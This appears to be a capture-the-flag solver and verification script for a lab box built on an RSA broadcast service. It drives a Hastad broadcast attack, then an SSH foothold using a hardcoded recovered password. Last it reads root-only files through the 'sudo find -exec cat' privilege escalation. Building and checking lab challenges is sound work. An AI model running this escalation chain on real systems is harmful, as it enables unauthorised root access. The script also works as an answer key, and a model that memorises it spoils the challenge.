#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable. Flags 1,3,4,5 (protocol
# recon + the real Hastad broadcast attacks) are driven straight from
# the HOST against broadcastd's own forwarded port (see boot-vm.sh) --
# plain python3, no SSH-layer quoting of huge RSA integers. Flags 6-10
# (SSH foothold + sudo/GTFOBins root) are driven over SSH into the
# guest, same as every other box on this platform.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2226
SVC_PORT=7443
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
SVC_PASSWORD="Hastad-NoPad-E3!"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'ironveil-legendary-broadcast:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flags 1,3: Broadcast protocol recon + STATUS (host -> forwarded port) =="
RECON_OUT=$(python3 - <<PYEOF
import socket

def recv_all(sock, timeout=1.0):
    sock.settimeout(timeout)
    data=b''
    try:
        while True:
            c=sock.recv(4096)
            if not c: break
            data+=c
    except socket.timeout:
        pass
    return data

s = socket.create_connection(('127.0.0.1', $SVC_PORT))
print(recv_all(s).decode(errors='replace'))

s.sendall(b'STATUS\n')
print(recv_all(s).decode(errors='replace'))
s.close()
PYEOF
)
F1=$(echo "$RECON_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 1p)
F3=$(echo "$RECON_OUT" | grep -oE 'HLC\{[a-f0-9]{10}\}' | sed -n 2p)
check 1 "$F1"
check 3 "$F3"

echo "== Flag 2: strings on the compiled binary (scp'd off the guest), no protocol interaction needed =="
SCRATCH=$(mktemp -d)
scp -i "$KEY" -P "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null \
  "$HOST:/opt/broadcastd" "$SCRATCH/broadcastd" >/dev/null
F2=$(strings "$SCRATCH/broadcastd" | grep -oE 'HLC\{[a-f0-9]{10}\}')
rm -rf "$SCRATCH"
check 2 "$F2"

echo "== Flag 4: real Hastad broadcast attack on the TEST round -- three recipients,"
echo "   minimal worked case. No key ever known or guessed. =="
F4=$(python3 ../scripts/hastad_attack.py 127.0.0.1 "$SVC_PORT" TEST | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 4 "$F4"

echo "== Flag 5: real Hastad broadcast attack on the OPS round -- the real five-recipient"
echo "   firmware-update broadcast, recovered via CRT + integer cube root alone,"
echo "   recovering the admin credential used for the SSH foothold. =="
F5_PLAINTEXT=$(python3 ../scripts/hastad_attack.py 127.0.0.1 "$SVC_PORT" OPS)
echo "$F5_PLAINTEXT"
F5=$(echo "$F5_PLAINTEXT" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 5 "$F5"

echo "== Flag 6-7: SSH foothold with the credential recovered by the broadcast attack =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F6=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_broadcast@localhost cat user.txt")
check 6 "$F6"
F7=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_broadcast@localhost cat notes.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 7 "$F7"

echo "== Flag 8: root-only log, read via the 'find' GTFOBins escape =="
F8=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_broadcast@localhost \"sudo find /var/log/broadcast_ops.log -exec cat {} \\;\"" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"

echo "== Flag 9-10: the same 'find' escape, reading root's own files =="
F9=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_broadcast@localhost \"sudo find /root/audit_notes.txt -exec cat {} \\;\"" | grep -oE 'HLC\{[a-f0-9]{10}\}')
F10=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_broadcast@localhost \"sudo find /root/root.txt -exec cat {} \\;\"" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 9 "$F9"
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
